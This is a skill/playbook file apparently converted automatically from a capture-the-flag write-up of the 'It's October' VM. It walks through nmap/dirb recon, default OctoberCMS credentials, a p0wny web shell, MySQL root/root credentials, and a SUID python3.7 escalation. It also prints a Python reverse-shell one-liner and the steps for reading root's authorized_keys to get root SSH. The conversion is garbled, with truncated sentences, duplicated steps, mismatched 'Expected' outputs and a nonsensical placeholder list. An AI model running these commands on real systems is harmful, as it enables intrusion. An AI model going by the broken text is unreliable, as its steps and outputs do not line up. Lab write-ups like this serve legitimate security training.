---
id: challenge-it-s-october-da2ae0
name: It's October
description: Nmap revealed: The mysql service didn't allow login remotely. Port 80 showed a brochureware site, with nothing much on it. Port 8080 revealed a site called 'my notes', with a full screen jpeg containing no information. A look at the source revealed a commented out mynote.txt which when browsed to, revealed: This didn't work via the ssh connection (which is wired to use ssh certs only, not username/password). However, a quick dirb on the port 80 website revealed a /backend, which provided a login screen for something called OctoberCMS. The creds worked here :)
category: web
triggers: [it s october, general, unknown, october]
tools: [nmap, dirb, wget, netcat, python, file]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: chrispritchard-ctf-writeups-979117c5bfca
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# It's October

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `chrispritchard-ctf-writeups-979117c5bfca.json` (`TECH-02AE10B47B676BCD`)
**Source validation:** `imported`

## When to use

- It's October
- general
- Unknown

## Steps

### 1. Recon

Nmap revealed: The mysql service didn't allow login remotely. Port 80 showed a brochureware site, with nothing much on it. Port 8080 revealed a site called 'my notes', with a full screen jpeg containing no information. A look at the source revealed a commented out mynote.txt which when browsed to, revealed: This didn't work via the ssh connection (which is wired to use ssh certs only, not username/password). However, a quick dirb on the port 80 website revealed a /backend, which provided a login

**Expected:** PORT STATE SERVICE 22/tcp open ssh 80/tcp open http 3306/tcp open mysql 8080/tcp open http-proxy ... user - admin password - adminadmin2

### 2. Enumeration

Browsing around I found a /armour user and home folder with nothing in it. Not much else. I decided to browse the octobercms folders and found a /config/database.php file, which revealed the local mysql instance had a nice root/root username/password on it. A quick look at the tables revealed little that stood out (since p0wny is not interactive I couldn't open the mysql cli - instead I had to execute on the same line: mysql -u root -proot -e "select TABLE_SCHEMA, table_name from information_sch

```bash
/usr/bin/newgrp
/usr/bin/su
/usr/bin/python3.7m
/usr/bin/passwd
/usr/bin/chfn
/usr/bin/chsh
/usr/bin/mount
/usr/bin/umount
/usr/bin/python3.7
/usr/bin/gpasswd
```

**Expected:** revealed the local mysql instance had a nice root/root username/password on it.

### 3. Enumeration (command 2)

Browsing around I found a /armour user and home folder with nothing in it. Not much else. I decided to browse the octobercms folders and found a /config/database.php file, which revealed the local mysql instance had a nice root/root username/password on it. A quick look at the tables revealed little that stood out (since p0wny is not interactive I couldn't open the mysql cli - instead I had to execute on the same line: mysql -u root -proot -e "select TABLE_SCHEMA, table_name from information_sch Documented artifact: lrwxrwxrwx 1 root root 9 Mar 26 2019 /usr/bin/python3 -> python3.7 -rwsr-xr-x 2 root root 4877888 Dec 20 13:18 /usr/bin/python3.7 -rwsr-xr-x 2 root root 4877888 Dec 20 13:18 /usr/bin/python3.7m lrwxrwxrwx 1 root root 10 Mar 26 2019 /usr/bin/python3m -> python3.7m

**Expected:** revealed the local mysql instance had a nice root/root username/password on it.

### 4. Improving my shell

The problem was that python3.7 -c "import os; os.system('whoami')" returned www-data still. I thought that what this meant was that python drops priveleges with the -c command. This is not true, but I didn't discover that until later. What I thought I needed was to open python interactively, and my p0wny shell wouldn't let me do that. So how to upgrade? nc wasn't there, neither was /dev/tcp. However, I had python obviously, so I used a oneliner from here: http://pentestmonkey.net/cheat-sheet/she

```bash
python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("{target_ip}",1234));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'
```

**Expected:** returned www-data still.

### 5. SSH and Victory

Interactively, I still got dropped privileges from os.system. However, regular python stuff worked fine. To test, I used: Browsing to that folder with p0wny shell, I could see the file was created and contained my content. Ok, great! I'm root! After I finished the whole VM I came back and tested using the p0wny shell without my upgraded reverse shell whether this worked: /usr/bin/python3.7 -c "fn = open('/home/armour/test2.txt', 'w'); fn.write('test'); fn.close();". It worked fine, so the upgrad

```bash
>>> fn = open("/home/armour/test.txt", "w");
fn = open("/home/armour/test.txt", "w");
>>> fn.write("hello world");
fn.write("hello world");
11
>>> fn.close();
fn.close();
```

**Expected:** >>> import os; >>> os.listdir("/root"); ['.bash_history', '.config', '.htaccess', 'proof.txt', '.bashrc', '.viminfo', '.wget-hsts', '.mysql_history', '.profile', '.python_history', '.gnupg', '.vim', '.ssh'] >>> ... >>> os.listdir("/root/.ssh"); ['authorized_keys'] >>> fn = open("/root/.ssh/authorized_keys", "r"); >>> text = fn.read(); >>> fn.close(); >>> print(text); ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQDh8yJoDAF1hceV9ogf+lsz4AJ+xeSYF8zf4qPbxboWITAwlIxAllAZuhKxEPdkRl66GV2r3mgk7mfSgjqoFPUYuYJBFA

### 6. SSH and Victory (command 2)

Interactively, I still got dropped privileges from os.system. However, regular python stuff worked fine. To test, I used: Browsing to that folder with p0wny shell, I could see the file was created and contained my content. Ok, great! I'm root! After I finished the whole VM I came back and tested using the p0wny shell without my upgraded reverse shell whether this worked: /usr/bin/python3.7 -c "fn = open('/home/armour/test2.txt', 'w'); fn.write('test'); fn.close();". It worked fine, so the upgrad

```bash
ssh root@{target_ip}
The authenticity of host '{target_ip} ({target_ip})' can't be established.
ECDSA key fingerprint is SHA256:DYZkjGYMu99f1Ml7F6XHJ+4Oh/GISu41/GP0Y+yMgpg.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '{target_ip}' (ECDSA) to the list of known hosts.
   ##############################################################################################
   #                                      Armour Infosec                                        #
   #                         --------- www.armourinfosec.com ------------                       #
   #                                    It's October                                            #
   #                               Designed By  :- Akanksha Sachin Verma                        #
   #                               Twitter      :- @akankshavermasv                             #
   ##############################################################################################

                                       IP:\4
                                       Hostname: \n

Debian GNU/Linux 10
Linux october 4.19.0-8-amd64 #1 SMP Debian 4.19.98-1 (2020-01-26) x86_64

The programs included with the Debian GNU/Linux system are free software;
the exact distribution terms for each program are described in the
individual files in /usr/share/doc/*/copyright.

Debian GNU/Linux comes with ABSOLUTELY NO WARRANTY, to the extent
permitted by applicable law.
Last login: Fri Mar 27 10:53:25 2020 from {target_ip}
root@october:~#
```

**Expected:** >>> import os; >>> os.listdir("/root"); ['.bash_history', '.config', '.htaccess', 'proof.txt', '.bashrc', '.viminfo', '.wget-hsts', '.mysql_history', '.profile', '.python_history', '.gnupg', '.vim', '.ssh'] >>> ... >>> os.listdir("/root/.ssh"); ['authorized_keys'] >>> fn = open("/root/.ssh/authorized_keys", "r"); >>> text = fn.read(); >>> fn.close(); >>> print(text); ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQDh8yJoDAF1hceV9ogf+lsz4AJ+xeSYF8zf4qPbxboWITAwlIxAllAZuhKxEPdkRl66GV2r3mgk7mfSgjqoFPUYuYJBFA

### 7. SSH and Victory (command 3)

Interactively, I still got dropped privileges from os.system. However, regular python stuff worked fine. To test, I used: Browsing to that folder with p0wny shell, I could see the file was created and contained my content. Ok, great! I'm root! After I finished the whole VM I came back and tested using the p0wny shell without my upgraded reverse shell whether this worked: /usr/bin/python3.7 -c "fn = open('/home/armour/test2.txt', 'w'); fn.write('test'); fn.close();". It worked fine, so the upgrad Documented artifact: root@october:~# cat proof.txt Best of Luck $2y$12$EUztpmoFH8LjEzUBVyNKw.9AKf37uZWPxJp.A3eop2ff0LbLYZrFq root@october:~#

**Expected:** >>> import os; >>> os.listdir("/root"); ['.bash_history', '.config', '.htaccess', 'proof.txt', '.bashrc', '.viminfo', '.wget-hsts', '.mysql_history', '.profile', '.python_history', '.gnupg', '.vim', '.ssh'] >>> ... >>> os.listdir("/root/.ssh"); ['authorized_keys'] >>> fn = open("/root/.ssh/authorized_keys", "r"); >>> text = fn.read(); >>> fn.close(); >>> print(text); ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQDh8yJoDAF1hceV9ogf+lsz4AJ+xeSYF8zf4qPbxboWITAwlIxAllAZuhKxEPdkRl66GV2r3mgk7mfSgjqoFPUYuYJBFA

## Placeholders to review

`AF_INET`, `SOCK_STREAM`, `SHA256`, `GP0Y`, `GNU`, `SMP`, `ABSOLUTELY`, `WARRANTY`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
